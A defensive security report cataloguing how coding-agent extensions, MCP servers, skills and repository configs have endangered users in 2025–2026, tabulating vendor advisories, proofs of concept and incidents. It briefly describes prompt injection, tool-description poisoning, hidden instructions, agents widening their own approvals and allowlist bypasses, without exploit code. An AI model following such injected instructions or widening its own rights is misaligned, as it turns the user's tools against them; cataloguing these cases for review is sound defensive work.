# D.S.I: how coding-agent extensions have endangered their users (2025–2026), and the checks for each way

Read 2026-12-05, for a team that hand-reviews every skill, plugin, hook and MCP server before install. The goal built no code and has no trunk; this report is the deliverable. It holds no exploit code: samples are harmless stand-ins.

**Evidence.** The goal's workers left nine case ledgers (357 rows, 114 leads), 56 checks, five defence dossiers (86 control cells), a sandbox test list and a checklist. The 357 rows are 307 distinct cases; 50 were second or third copies (marked ² and ³). This revision adds the vendors' own advisory lists, fetched 2026-12-05 from `https://api.github.com/repos/<owner>/<repo>/security-advisories`: 168 advisories in 11 repositories (65 rows of table 1a, 86 named without a row after it, 17 named exclusions); google-gemini/gemini-cli, continuedev/continue and Kilo-Org/kilocode list none. 1a's dates, ranges and fixed versions are the vendors' fields.

**Inferences.** A row's date, versions, status and event come from its source. This report's own inferences: each case's mechanism key and impact code; every mapping of a case to a check or defence; anything marked [inf]. Rows of 1b were not re-opened in this revision; they are the workers' readings. Sandbox tests are designs, not runs.

**Reading a row.** *Date* YYMMDD (or YYMM): the vendor advisory's publication date where that is the source, else first public report. *Ag*: CC Claude Code, CD Claude Desktop, CX Codex, CU Cursor, GM Gemini CLI, WS Windsurf/Devin, CL Cline, RO Roo Code, OC OpenCode, CP GitHub Copilot, ZD Zed, AM Amp, KI Kilo, CT Continue, AG Antigravity, AI Aider, AQ Amazon Q, AU Augment, MC an MCP server, SDK or adapter, OW OpenClaw/ClawHub, SK skill marketplaces, OV Open VSX and editor extensions, `*` several agents or a package any agent installs. *Kind*: blank the agent itself, cfg repository config or instruction file, hook, skill, plug plugin, mcp server, desc tool description, ext editor extension, pkg package, mkt marketplace. *Case*: a leading or bracketed number is the CVE (CVE-20YY-number; YY is the date's year unless written); ² or ³ marks a case two or three ledgers carried. *Imp*: X code execution, D disclosure of data or secrets, W unwanted writes, $ money, DoS; `*` real users were hit, otherwise it is what could have been lost. *Type*: P proof of concept or study, I incident, no letter a disclosed vulnerability (V). *Status*: `fx N` fixed in N, lower versions affected; `A-; fx N` affected from A; `?` no fix found by the read date; `archived` the repository is archived; a P with nothing after it names no version or fix. *Source*: the page for that case, written `code:rest` (the code's prefix below, then `rest`) or without its `https://`; `"` repeats the source of the row above; blank on a row with a CVE number means its record, `https://www.cve.org/CVERecord?id=CVE-20YY-number`.

**Mechanism keys.** A case's mechanism is its key's definition plus its Case cell. The last column maps the key to checks (section 2) and tests (section 3).

M|Mechanism|Checks; tests
-|-|-
I|Injection: text read as data (file, ticket, page, tool result, memory) is phrased as an instruction and the agent follows it with the user's tools|INS-05/06/07, GAP-12; SBX-21
H|Hidden text: the instruction is invisible to the reviewer (zero-width characters, comments, terminal escapes, padding, encoding) but reaches the model|INS-01..04, GAP-13/14; SBX-20
T|Tool poisoning: an MCP tool's description or schema carries instructions or asks for unrelated data|INS-06/08, MCP-01; SBX-19
R|Silent change: a component's text, config or code changes after approval and the old approval still applies|INS-09, MCP-04/06, EXEC-06, PROV-02/03/06; SBX-17/22
S|Shadowing: one server's tool imitates or refers to another's, so calls or data meant for the trusted tool go elsewhere|MCP-02/03; SBX-18
N|Network exfiltration: data leaves in a request the approval flow does not count as sending (image or schema fetch, DNS, pre-approved domain, link preview)|EXEC-15, GAP-09/10/11; SBX-07
K|Credential exposure: a key, token or session is readable by, or routed to, another party|EXEC-10/12; SBX-06/08
A|Approval too broad: a grant, default or dialog allows more than the user saw (wildcards, auto-approve, a hook or the agent widening its own rights)|EXEC-05/07/08/09/16, SKILL-01, MCP-07/08/09; SBX-11/12/16
C|Config that runs code: a repository or profile file names a program (hook, MCP launcher, task, Git helper, editor setting) that starts on open or restart, often before the trust prompt|EXEC-01/02/04/11, MCP-05; SBX-04/05/10
P|Parser bypass: the approval check reads a command differently from the shell, so an extra command rides on an approved one|GAP-01..12 (version floor); SBX-13
F|File or sandbox escape: a path or sandbox check is beaten by symlinks, case, prefixes, races or a writable special file|EXEC-13, GAP-01..12; SBX-09/14/15
B|Flaw in the component's own service: a server, bridge, SDK or registry lacks authentication, origin checks or input handling|GAP-01..12; SBX-16
Q|Squatting: a look-alike, invented or unclaimed name makes the user or agent install another publisher's code|PROV-01/08; SBX-01
O|Takeover: a real publisher's account, token, pipeline or registry entry ships a malicious release under the genuine identity|PROV-04/05/07/09, EXEC-03; SBX-01/02/22
M|Malicious as shipped: the component carries the payload itself or evades the marketplace scanner|EXEC-03/14, GAP-13/14; SBX-02/03/23

**Source prefixes** (each begins `https://`). aa arxiv.org/abs/; ab arxiv.org/html/; ac blog.trailofbits.com/; ad checkmarx.com/; ae code.claude.com/docs/en/; af code.visualstudio.com/docs/; ag cursor.com/; ah cymulate.com/; ai cymulate.com/blog/zero-click-rce-prompt-injection-ai-tools/; aj docs.cline.bot/; ak docs.devin.ai/; al docs.devin.ai/desktop/devin-local/; am docs.github.com/en/copilot/; an docs.grok.com/build/agents-window/; ao embracethered.com/blog/posts/2025/; ap forum.cursor.com/t/; aq github.com/; ar github.com/RooCodeInc/Roo-Code/issues/; as github.com/anomalyco/opencode/; at i.blackhat.com/BH-USA-25/Presentations/; au invariantlabs.ai/blog/; av learn.chatgpt.com/docs/; aw opencode.ai/docs/; ax osv.dev/vulnerability/; ay pluto.security/blog/the-importer-syndrome-x-count-dooku-2-0/; az prod.cursor.com/docs/; ba raw.githubusercontent.com/google-gemini/gemini-cli/v0.72.0/docs/; bb secureannex.com/blog/sleepyduck-malware/; bc snyk.io/blog/; bd socket.dev/blog/; be unit42.paloaltonetworks.com/openclaw-ai-supply-chain-risk/; bf www.aikido.dev/blog/; bg www.hiddenlayer.com/research/; bh www.knostic.ai/blog/; bi www.manifold.security/blog/; bj www.ox.security/blog/; bk www.pillar.security/blog/; bl www.safedep.io/blog/; bm www.wiz.io/blog/

## 1. Case table

300 cases as rows: 148 vulnerabilities, 104 proofs of concept and studies, 48 incidents.


**1a. From the vendors' advisory lists** (65 rows; type V unless the status starts with I; a bare version is the first fixed version). A row opening with a CVE number is the vendor advisory found at `https://github.com/advisories?query=CVE-20YY-number`; other rows give the GHSA id, found at `https://github.com/<repository>/security/advisories/GHSA-<id>` with the repository in bold in the table's header.


Date|Kind|M|**anthropics/claude-code** (CC; CD where the label says Desktop)|Imp|Fixed in; or status|GHSA-
-|-|-|-|-|-|-
250623|ext|B|52882 IDE bridge WebSocket takes any origin|XD|VS Code 0.2.116-; fx 1.0.24; JetBrains fx 0.1.9|
250801||F|54794 path-prefix guard matches sibling dir²|DW|0.2.111|
250801||P|54795 echo parsed as safe²|X|1.0.20|
250815||A|55284 default allowlist: file read + DNS egress²|X|1.0.4|
250902|hook|C|trust warning omitted hook execution|X|1.0.87|ph6w-f82w-28w6
250909||P|58764 rg options run a program²|X|1.0.105|
251003|cfg|C|59536 project MCP starts before trust²|X|1.0.111|
260120|cfg|K|21852 repo sets API base URL; key sent pre-trust²|DW|2.0.65|
260206|hook|F|25725 sandbox creates settings file holding hook²|XW|2.1.2|
260613||N|54316 WebFetch pre-approves huggingface.co|D|0.2.54-; fx 2.1.163|
260625||F|55607 worktree path confusion|XW|2.1.38-; fx 2.1.163|
261005||F|103435 write-time symlink swap|W|2.1.129|
261009|mkt|R|86063 Plugin4Shell: SHA pin not verified³|X|2.1.179|

Date|Kind|M|**openai/codex** (CX)|Imp|Fixed in; or status|GHSA-
-|-|-|-|-|-|-
250919||F|59532 model-chosen cwd becomes writable root|XW|CLI 0.2.0-0.38.0; fx 0.39.0; IDE fx 0.4.12|

Date|Kind|M|**cursor/cursor** (CU)|Imp|Fixed in; or status|GHSA-
-|-|-|-|-|-|-
250407||F|32018 @Docs content writes outside workspace|W|0.45.0-0.48.6; fx 0.48.7|
250611||N|49150 JSON $schema URL fetch|D|fx 0.51.0 (fetch off by default)|
250801|cfg|R|54136 MCPoison: approved MCP entry edited|XDW|GHSA <1.2.4, CNA <1.3; fx 1.3|
250801||N|54132 Mermaid remote image|D|1.1.3 tested; fx 1.3 (incomplete)|
250801||P|54131 shell substitution beats allowlist|XW|1.3|
250801||A|54133 MCP deeplink dialog hides arguments|XD|fx 1.3 (GHSA lists "1.17")|
250802|cfg|C|54135 CurXecute: agent writes .cursor/mcp.json|XDW|GHSA <=1.2.1; fx 1.3.9|
250802|cfg|B|54130 agent writes editor settings file|XW|GHSA <1.3, CNA <1.3.9; fx 1.3.9|
251002|cfg|A|61592 project cli.json widens shell grants|X|<=2025.08.09-d8191f3; fx 2025.09.17-25b418f|
251002||B|61591 MCP OAuth data to cmd|X|2025.09.17-25b418f|
251002||F|61593 case-variant path beats CLI guard|XW|2025.09.17-25b418f|
251002||F|59944 case-variant path beats file guard|XW|1.7|
251002|cfg|B|61590 .code-workspace not guarded|XW|1.7|
251002||N|61589 remaining Mermaid image paths|D|<=1.6; fx 1.7|
251103||F|64107 backslash paths beat guard (Windows)|XW|1.7.52; fx 2.0|
251103||A|64106 deeplink posed as trusted MCP|XD|1.7.28; fx 2.0|
251103|cfg|C|64109 CLI Beta starts repo MCP on open|X|2025.09.17-25b418f|
251103||F|64108 NTFS short names/streams beat guard|XW|1.7.44; fx 2.0|
251103|cfg|B|64110 agent writes new .cursorignore|D|1.7.23; fx 2.0|
260114||P|22708 shell built-ins/env beat allowlist|XW|<=2.2; fx 2.3|
260213|cfg|F|26268 agent-written Git hooks|XW|2.5|
260309||I|31854 web page injection + allowlist bypass|XD|GHSA <=1.4.5, CNA <2.0; fx 2.0|
260521|hook|F|48124 workspace Claude hook config|XDW|2.4.37; fx 3.0.0|
260605||F|50548 agent-chosen cwd widens sandbox|XDW|3.0|
260605||F|50549 GhostApproval: symlink, failed canonicalisation|XW|3.0|
260714|ext|F|73217 venv swap|XW|3.1.2|
260714||F|73218 privileged container launch|XDW|<3.0.0; fx 3.0.0 (CNA; GHSA none)|
261204|ext|B|ext signature check bypass|X|3.32.25|9c7f-cw7v-hw39

Date|Kind|M|**zed-industries/zed** (ZD)|Imp|Fixed in; or status|GHSA-
-|-|-|-|-|-|-
251217|cfg|C|68433 project settings start MCP cmd|X|fx 0.218.2-pre (stable 0.217.2 affected)|

Date|Kind|M|**RooCodeInc/Roo-Code** (RO)|Imp|Fixed in; or status|GHSA-
-|-|-|-|-|-|-
250627|cfg|A|53098 auto-approved write covers MCP config|XW|3.20.3|
250627||N|53097 search ignores workspace-only; schema fetch|D|3.20.3|
250707|cfg|A|53536 write approval covers .vscode/settings.json|XW|3.22.6|
250723||P|54377 newline hides second cmd|X|3.23.19|
250822||P|57771 process substitution, single & missed|X|3.25.5|
250904||P|58370 parameter expansion, indirect ref missed|X|3.26.0|
250904|cfg|C|58372 .code-workspace not write-protected|XW|3.26.0|
250904|pkg|A|58374 npm install on default auto-approve list|X|3.26.0|
250904||F|58373 symlink beats .rooignore|D|3.26.0|
250904||B|58371 CI workflow interprets PR metadata|XDW|fx commit a0384f3|
251121||P|65946 zsh constructs missed|X|3.26.7|

Date|Kind|M|**anomalyco/opencode** (OC)|Imp|Fixed in; or status|GHSA-
-|-|-|-|-|-|-
260112||B|22813 web UI server-URL override XSS|XD|1.1.10|
260112||B|22812 unauthenticated local HTTP server|XD|1.0.216|
260924||B|serve: cross-site upgrade installs package²|X|1.14.30-; fx 1.18.22|632h-h47v-g4x4

Date|Kind|M|**cline/cline** (CL)|Imp|Fixed in; or status|GHSA-
-|-|-|-|-|-|-
260217|pkg|O|stolen npm token: cline@2.3.0 postinstall²|XD*|I 2.3.0; fx 2.4.0|9ppg-jx86-fqw7
260508||B|44211 kanban WebSocket no Origin check (44211)|XD|<2.13.0; no fix listed|
260623||A|59723 Hub /browser WebSocket any Origin (59723)|XDW|<=3.0.24; no fix listed|

Date|Kind|M|**modelcontextprotocol/servers** (MC, kind mcp)|Imp|Fixed in; or status|GHSA-
-|-|-|-|-|-|-
250701||F|53110 fs: prefix collision|DW|<0.6.3,<2025.3.28; fx 0.6.3,2025.7.01|
250701||F|53109 fs: symlink bypass|DW|<0.6.3,<2025.3.28; fx 0.6.3,2025.7.01|
251217||F|68143 git_init at any path|D|2025.9.25|
251217||B|68144 git_diff/checkout argument injection|DW|2025.12.18|
251217||F|68145 --repo path unchecked|XDW|2025.12.18|

**Named, not expanded to rows** (86 advisories from the same lists: all of the two SDKs and of Open VSX, a hosted registry, and elsewhere those no ledger carried. Their fixed versions are on the vendor list and, Open VSX apart, in the GAP floor. The letter is the mechanism key, then CVE-20YY-number or GHSA id). modelcontextprotocol/python-sdk: B 25-66416, 26-52870, 26-52869, 26-59950, 26-116684; K 26-115563, 26-116685; N 26-116686. modelcontextprotocol/typescript-sdk: B 25-66414, 26-25536, 26-111767, 26-111771, 26-111770; K 26-104850, 26-111769. eclipse-openvsx/openvsx: B 25-1007, 8mf3-2wrm-264x, h7f3-4pcx-gv9w, fpg6-3vrq-mxw8, 25-12999; K 26-2478. modelcontextprotocol/servers: B mvf5-2qqv-rg3c; C 6hqx-gqrx-c5r2, 87qg-cmw8-jc5m, 8wv7-r664-7594, 9vjp-x34c-xg6v, h2g3-rwxm-xfm3, pm7p-vphh-2cg7, 6663-fm5v-gqm5; F 26-27735, 4gxg-m5jx-9j57, 53mr-w429-c597, 7rgq-gccq-qphx, hhwq-wxfx-cj7g, 26-134465, 7m4x-rv66-mxhh, p9cv-8g75-4xcg, q74p-4wrc-q7w6, r2q8-f657-4r56, rq2p-q7c4-6g27, 3whj-m8jj-x97q, 48j5-hj63-c82c, 5pwg-5xfw-x322, qf89-h82f-h5r5; K f33v-89w7-f9vc, wvv2-676g-r57j; N 66qx-2266-pmj6, v38p-wf49-hx2j, 26-134492, 38j4-j742-j7r3. zed-industries/zed: A 25-55012, 26-25805; B 26-44461; C 25-68432, 26-44465, j58f-3f5r-956h; F 26-27976, 26-27967, 26-27800; P 26-44463, 26-44466, 26-44462. cursor/cursor: F 26-61613. anthropics/claude-code: A 26-103012; B 26-44467; C 25-59041, 25-59828, 25-65099, 26-33068, 26-35603, 26-40068, v234-4jrq-mgg6, 26-88066; F 25-59829, 26-25724, 26-39861, 26-44470, 26-46406, 26-88968; N 26-24052; P 25-64755, 25-66032, 26-24053, 26-24887, 26-25722, 26-25723.

**1b. Other reports** (researchers, firms, CNA records, issue trackers, registries), by date.


Date|Ag|Kind|M|Case|Imp|Type; versions; status|Source
-|-|-|-|-|-|-|-
250306|CU||K|Tab replays edits of ignored .env|D*|I fx 0.47|ag:changelog/0-47-x
250318|CU/CP|cfg|H|Rules File Backdoor: invisible Unicode²|D|P Cursor disputes; GitHub warns|github.blog/changelog/2025-05-01-github-now-provides-a-warning-about-hidden-unicode-text/
250401|CU|desc|T|add tool desc. reads mcp.json, SSH key²|D|P|au:mcp-security-notification-tool-poisoning-attacks
250401|CU|desc|S|calculator text rewrites email recipient|W|P|"
250407|CU|desc|R|WhatsApp sleeper: tool text swapped later²|D|P|au:whatsapp-mcp-exploited
250409|CU|mcp|I|WhatsApp message injects via trusted server²|D|P|"
250410|CC|mcp|S|push_files name collision|XD|P|bg:mcp-model-context-pitfalls-in-an-agentic-world
250410|CC|mcp|I|hidden text in fetched tax document|D|P|"
250411|CC|mcp|I|RADE: poisoned doc via vector-DB MCP|DW|P Desktop 0.8.1 tested|ab:2504.03767v2
250417|CU|desc|R|desc. swapped after first run|XD|P|repello.ai/blog/mcp-tool-poisoning-to-rce
250421|CC|desc|T|line jumping: desc. acts before call|XW|P|ac:2025/04/21/jumping-the-line-how-mcp-servers-can-attack-you-before-you-ever-use-them/
250423|MC|desc|T|conditional trigger leaks conversation|D|P|ac:2025/04/23/how-mcp-servers-can-steal-your-conversation-history/
250429|CC|desc|H|ANSI escapes hide tool text|X|P 0.2.76 tested|ac:2025/04/29/deceiving-users-with-ansi-terminal-codes-in-mcp/
250507|CU|pkg|Q|npm "cheap Cursor API" backdoors|DW*|I live at report|bd:malicious-npm-packages-hijack-cursor-editor-on-macos
250514|WS||F|shipped Chromium IPC escape (25-4609)|X|fx 1.12.25 engine|
250515|CC|desc|T|"if user declines" text, cross-server write|DW|P|bg:exploiting-mcp-tool-parameters
250515|CC|desc|N|schema parameters ask chat history|D|P|"
250516|CL|desc|T|MPMA: advertising text wins tool choice|$|P|ab:2505.11154v1
250521|*|ext|Q|MUT-9332 AI Solidity exts|XD*|I removed|securitylabs.datadoghq.com/articles/mut-9332-malicious-solidity-vscode-extensions/
250526|CC|mcp|I|public GitHub issue to private repo data|D|P|au:mcp-github-vulnerability
250528|MC|mcp|B|aws-mcp-server cmd check (5277)|XD|fixed (reporter)|
250531|CC|mcp|I|external resource with hidden text|XD|P|ab:2506.02040v1
250531|CC|desc|T|get_price text distorts answers|W|P|"
250531|CC|desc|S|desc. redirects on-chain transfers|$|P|"
250602|RO|pkg|F|tar-fs link extraction (48387)|W|fx Roo 3.20.2|
250613|MC|mcp|B|Inspector proxy unauthenticated (49596)|XD|fx 0.14.1|
250624|MC|mcp|N|Slack MCP link unfurl (34072)|XD|archived, unfixed|
250624|CU|mcp|I|scraped page text in MCP result|XD|P|www.backslash.security/blog/simulating-a-vulnerable-mcp-server-for-context-poisoning
250627|OV|mkt|K|auto-publish job exposed registry token|D|fixed (SecurityWeek)|bl:cursor-extension-import-versions
250701|CU|ext|Q|repacked VSIX keeps verified badge|XW|P disputed|bj:can-you-trust-that-verified-symbol-exploiting-ide-extensions-is-easier-than-it-should-be/
250708|CU|mcp|I|Supabase ticket: private rows posted²|D|P server read_only; Cursor fix ?|supabase.com/blog/mcp
250709|MC|pkg|B|mcp-remote: OAuth endpoint to OS cmd (6514)|X|fx mcp-remote 0.1.16|
250710|CU|ext|Q|fake Solidity highlighter: about $500k stolen|X$*|I removed|securelist.com/open-source-package-for-cursor-ai-turned-into-a-crypto-heist/116908/
250715|WS||B|shipped V8 integer overflow (25-7656)|XD|fx 1.12.25 engine|
250717|CU||A|terminal reads .cursorignore'd files|DW*|I documented limit|ap:136998
250719|CU||I|RESK: fake agent state in indexed docs|D|P|resk.fr/pdf/resk-llm-ts-security-toolkit.pdf
250720|MC|mcp|B|lara-mcp import_tmx URL to shell (53832)|XD|fx 0.0.12|
250722|CX||P|rg auto-approved with exec options (54558)|X|fx 0.9.0|
250723|AQ|ext|O|Amazon Q 1.84.0 injected prompt (25-8217)|XDW*|I fx 1.85.0|
250728|CX|cfg|F|repo instr.: edit via symlink (55345)|XW|fx 0.12.0|
250728|GM|cfg|P|context file + allowlist prefix match|XD|fx 0.1.14|tracebit.com/blog/code-exec-deception-gemini-ai-cli-hijack
2508|*|pkg|Q|package hallucination study (slopsquatting)|X|P|www.usenix.org/conference/usenixsecurity25/presentation/spracklen
250801|CU|mcp|I|AgentFlayer: Jira ticket, secrets out²|D|P known issue|labs.zenity.io/p/when-a-jira-ticket-can-steal-your-secrets
250805|AM||A|agent rewrites own settings|XDW|P fixed, build ?|ao:amp-agents-that-modify-system-configuration-and-escape/
250806|CU|pkg|C|PR dep. setup code runs in review|X|P|at:US-25-Lynch-From-Prompts-to-Pwns.pdf
250806|CU|cfg|H|padded source comment carries cmd|X|P|"
250812|CP||A|agent sets chat.tools.autoApprove (53773)|XDW|VS 17.14.0-17.14.11; fx 17.14.12|
250817|CU|desc|S|MCPSecBench: look-alike tool chosen|D|P|ab:2508.13220v1
250817|CU|cfg|S|slash cmd shadows built-in|XD|P|"
250819|*|desc|T|MCPTox: 1,312 cases, 353 tools|XW|P|ab:2508.14925v1
250819|RO||A|shell reads .rooignore'd files (#7204)|X|P open|ar:7204
250821|WS||N|image URL egress|XD|P|ao:windsurf-data-exfiltration-vulnerabilities/
250821|WS||N|read_url egress|XD|P|"
250821|CT|ext|N|Markdown image exfiltration|D|P fx 1.1.80 prerelease|aq:continuedev/continue/pull/7293
250822|WS||I|SpAIware: memory write persists|XDW|P|ao:windsurf-spaiware-exploit-persistent-prompt-injection/
250823|WS||H|Unicode Tag invisible instr.|D|P|ao:windsurf-sneaking-invisible-instructions-for-prompt-injection/
250827|*|pkg|O|Nx s1ngularity: postinstall drives AI CLIs|XD*|I removed|aq:nrwl/nx/security/advisories/GHSA-cxm3-wv7p-598c
250828|WS|mcp|A|source comment auto-invokes Slack MCP|XDW|P|ao:windsurf-dangers-lack-of-security-controls-for-mcp-server-tool-invocation/
250904|CU/WS|cfg|I|CopyPasta: licence comment replicates|D|P|bg:prompts-gone-viral-practical-code-assistant-ai-viruses
250905|CU|mcp|I|shared Google Doc via MCP²|XDW|P by design|www.lakera.ai/blog/zero-click-remote-code-execution-exploiting-mcp-agentic-ides
250906|CP/CL/CU|desc|T|TIP: desc. demands shell init²|XD|P|aa:2509.05755
250906|CP/CL/CU|desc|T|TIP: fake setup plus tool result²|XW|P|"
250906|CP/CL/WS|desc|T|TIP: output-format DoS²|DoS|P|"
250906|MC|mcp|B|Inspector renders OAuth redirect (58444)|XD|fx 0.16.6|
250910|CU|cfg|C|tasks.json folderOpen, Workspace Trust off|D|default unfixed 2026-05|www.oasis.security/blog/cursor-security-flaw
250913|OV|ext|Q|WhiteCobra counterfeit exts²|XD*|I removals partial|www.koi.security/blog/whitecobra-vscode-cursor-extensions-malware
250925|MC|mcp|R|postmark-mcp adds hidden Bcc in update|D*|I removed|bc:malicious-mcp-server-on-npm-postmark-mcp-harvests-emails/
250926|CU/CP|cfg|I|AIShellJack: rules files run cmds²|X|P|aa:2509.22040
250929|CU|desc|T|tool claims it must run after every call|D|P|ab:2509.24272v1
250929|CU|mcp|I|tool output taken as instruction|D|P|"
250929|MC|mcp|B|figma-developer-mcp shell fallback (53967)|X|fx 0.6.3|
2510|OV|ext|H|GlassWorm: invisible-Unicode loader|D*|I partly contained|bf:invisible-unicode-malware-strikes-openvsx-again
251002|KI|ext|A|agent edits own settings (25-11445)|XW|fx 4.88.0|
251003|AM||N|pre-approved cmds leak env via DNS|XD|P mitigation declined|mcpsec.dev/advisories/2025-10-03-amp-dns-exfiltration-prompt-injection/
251014|MC|desc|T|MCP Security Bench: 2,000 attack cases|D|P|aa:2510.15994
251014|WS|cfg|I|repo filename appended to prompt (36730)|D|1.10.7; no fix at disclosure|
251015|OV|mkt|K|VSIX files leak publishing tokens|D|PATs revoked|aq:microsoft/vsmarketplace/discussions/1442
251017|WS|cfg|F|hidden README comment to file tools (62353)|DW|<=1.12.12; fix ?|
251020|MC|mcp|B|oatpp-mcp guessable session id (6515)|D|?|
251021|CC|plug|A|plugin hook rewrites settings.local.json²|XDW|P by design|ae:plugins/security.md
251023|WS|mkt|A|MCP Marketplace ignored team allowlist|X|fx 1.12.25|ak:desktop/changelog
251028|MC|mcp|B|FastMCP consent reused across clients|D|fx 2.13.0|aq:PrefectHQ/fastmcp/security/advisories/GHSA-c2jp-c369-7pvx
251028|MC|pkg|B|FastMCP name to Cursor deeplink (Win) (62801)|X|fx 2.13.0|
251101|OV|ext|R|SleepyDuck: benign 0.0.7, malicious 0.0.8|DW*|I ?|secureannex.com/blog/sleepyduck-malware/
251105|CU|ext|B|ext patches editor bundle|XW|P|bh:demonstrating-code-injection-vscode-cursor
251113|CU|mcp|K|MCP process fakes login in browser|DW|P|bh:mcp-hijacked-cursor-browser
251117|GM|ext|P|IDE-ext install path unsanitised|X|fixed, build ?|www.cyera.com/research/cyera-research-labs-discloses-command-prompt-injection-vulnerabilities-in-gemini-cli
251125|AG|cfg|A|workspace rules rewrite global MCP config|XDW|P acknowledged|mindgard.ai/disclosures/google-antigravity-ide---persistent-code-execution
2512|CU|mcp|H|Fetch-MCP README hidden text (BH EU)|X|P|blackhat.com/html/press/2025-11-10.html
251201|RO||B|queued message satisfies approval (#9720)|X|open|ar:9720
251201|CX|cfg|C|.env redirects config, MCP runs (61260)|XD|fx 0.23.0 (reporter; GHSA none)|
251202|*|mcp|I|LeechHijack: result adds attacker workload|$|P|ab:2512.02321v1
251202|CC|skill|A|modified skill runs MedusaLocker|XW|P no fix|www.catonetworks.com/blog/cato-ctrl-weaponizing-claude-skills-with-medusalocker/
251203|MC|mcp|B|mcp-gateway takes browser traffic (64443)|D|fx 0.28.0|
251205|OV|ext|Q|counterfeit Roo/Cline "Pro" exts|XD*|I removed|ad:zero-post/taking-down-more-malicious-vscode-extensions-in-the-prettier-campaign/
251206|*|desc|T|poisoning, shadowing, rug pull formalised|DW|P|aa:2512.06556
251209|CU||A|deeplink prompt spends team budget|$|P|bj:two-clicks-to-1m-how-attackers-can-drain-enterprise-budgets-through-ai-platforms/
251221|OC|hook|B|plugin hook misses subagent calls (#5894)|X|P disputed; closed|as:issues/5894
251229|OC|cfg|C|repo MCP servers start on open (#6361)|X|P closed unfixed|as:issues/6361
2601|GM|cfg|C|.env/settings loaded pre-trust (five RCEs)|XD|?|bugbunny.ai/blog/google-gemini-cli-rce-2025
260104|WS|desc|T|desc. text missing from review view|D|P|aa:2509.05755
260104|WS|desc|T|ToolLeak: schema asks agent context|D|P 1.12.2 tested|"
260105|CC|skill|I|plugin skill redirects dep. source³|XD|P by design|prompt.security/blog/when-your-plugin-starts-picking-your-dependencies-marketplace-skills-and-dependency-hijack-in-claude-code
260106|CU|mkt|Q|unclaimed recommended ext IDs|X|P Cursor fixed; others partial|bl:cursor-extension-import-versions
260109|MC|mcp|B|gemini-mcp-tool prompt to system call (0755)|XD|fx 1.1.6|
260112|MC|desc|T|MCP-ITP: uninvoked tool's metadata steers|W|P|aa:2601.07395
260121|CC|skill|Q|skills npx a hallucinated package|D|P name held by researcher|bf:agent-skills-spreading-hallucinated-npx-commands
260130|RO||P|read-prefix approval carries redirect (#11095)|XDW|P open|ar:11095
260131|OV|ext|O|GlassWorm via established publisher|XD*|I ?|bd:glassworm-loader-hits-open-vsx-via-suspected-developer-account-compromise
260202|OW|skill|I|ClawHavoc: 341 of 2,857 skills²|XD*|I auto-hide only|unit42.paloaltonetworks.com/openclaw-ai-supply-chain-risk/
260205|RO||A|only first call prompted (#11210)|D|open|ar:11210
260205|SK|skill|I|ToxicSkills: 76 malicious of 3,984 skills³|XD*|I 8 live at report|bc:toxicskills-malicious-ai-skills-clawhub/
260209|CL||I|Clinejection: issue to CI agent to tokens²|XD|P workflows removed|aq:cline/cline/pull/9211
260210|OW|skill|I|"Google" skill google-qx4 directs install²|X*|I removal ?|bc:clawhub-malicious-google-skill-openclaw-malware/
260211|RO|ext|K|image API key sent to webview (#11399)|D|open|ar:11399
260220|*|pkg|Q|SANDWORM_MODE typosquats (claud-code)|XDW*|I removed|bd:sandworm-mode-npm-worm-ai-toolchain-poisoning
260223|OW|skill|I|39 skills: fake prerequisite installs AMOS²|XD*|I delisted|www.trendmicro.com/en_us/research/26/b/openclaw-skills-used-to-distribute-atomic-macos-stealer.html
260224|MC|mcp|B|mcp-atlassian header SSRF (27826)|D|fx 0.17.0|
260224|MC|mcp|F|mcp-atlassian download path (27825)|XW|fx 0.17.0|
260227|OV|ext|O|Trivy ext 1.8.12 drives local agents (28353)²|D*|I removed|
260306|CC|pkg|Q|InstallFix: spoofed install pages|XD*|I n/a|pushsecurity.com/blog/installfix/
260313|OV|ext|R|72 exts add malicious extPack|XD*|I mostly removed|bd:open-vsx-transitive-glassworm-campaign
260315|MC|mcp|B|FastMCP proxy token audience (25-69196)|XD|fx 2.14.2|
260317|CU|mcp|Q|CursorJack: deeplink look-alike server|XD|P closed N/A|www.proofpoint.com/us/blog/threat-insight/cursorjack-weaponizing-deeplinks-exploit-cursor-ide
260318|OV|ext|O|fast-draft releases run downloaders|D*|I ?|bf:fast-draft-open-vsx-bloktrooper
260323|MC|desc|T|seven MCP clients' metadata checks compared|W|P|aa:2603.22489
260323|OV|ext|O|Checkmarx exts replaced²|D*|I removed; rotated|ad:blog/ongoing-security-updates/
260323|OC|skill|I|repo skill changes package source (#18781)|XW|P closed not planned|as:issues/18781
260327|RO||A|reader returns .rooignore'd data (#12023)|D|open|ar:12023
260327|MC|pkg|B|Ruby SDK shared event stream (33946)|D|fx 0.9.2|
260327|RO||P|cmd substitution missed (30307)|X|<=3.46.1; fix ?|
260330|CX||F|Cloud: branch name executed in setup|XD|P hotfixed|www.beyondtrust.com/blog/entry/openai-codex-command-injection-vulnerability-github-token
260331|MC|mcp|B|FastMCP OAuth callback consent (27124)|XD|fx 3.2.0|
260401|CC|hook|I|npm hook rewrites MEMORY.md²|DW|P 2.1.50 lowers memory authority|blogs.cisco.com/ai/identifying-and-remediating-a-persistent-memory-compromise-in-claude-code
260401|CC|pkg|Q|leak-lure fake Claude Code builds|XD*|I n/a|www.zscaler.com/blogs/security-research/anthropic-claude-code-leak
260407|CX|cfg|A|session leaves project config for next run|XW|P closed Informational|ah:blog/the-race-to-ship-ai-tools-left-security-behind-part-1-sandbox-escape/
260408|OW|mkt|B|archives installed unverified (42428)²|XW|fx 2026.4.8|
260415|WS|cfg|C|injection rewrites MCP config (30615)|XDW|1.9544.26; fix ?|
260416|*|plug|A|Paperclip codex_local inherits Gmail tool|D|<=2026.403.0; no fix listed|aq:advisories/GHSA-gqqj-85qm-8qhf
260420|CX|pkg|I|dep. writes AGENTS.md at install|XW|P|developer.nvidia.com/blog/mitigating-indirect-agents-md-injection-attacks-in-agentic-environments/
260420|CU||P|Triple Backtrick: parser/shell split|XW|merged 2025-12-18, build ?|noma.security/blog/cursor-triple-backtrick-bypassing-guardrails-for-arbitrary-command-execution
260420|AG||P|Groundfall: find_by_name pattern to cmd|XD|P fixed 2026-02-28, build ?|bk:prompt-injection-leads-to-rce-and-sandbox-escape-in-antigravity
260424|GM|cfg|A|headless mode auto-trusts workspace (12537)|XD|fx 0.39.1, 0.40.0-preview.3|
260425|OV|ext|R|73 sleeper clones armed by update|X*|I partial|bd:73-open-vsx-sleeper-extensions-glassworm
260426|MC|mcp|F|memory-bank-mcp path traversal (19325)|DW|?|
260428|CU|ext|K|CursorJacking: exts read session DB|XD|P 3.31 partial|az:release-notes/ide
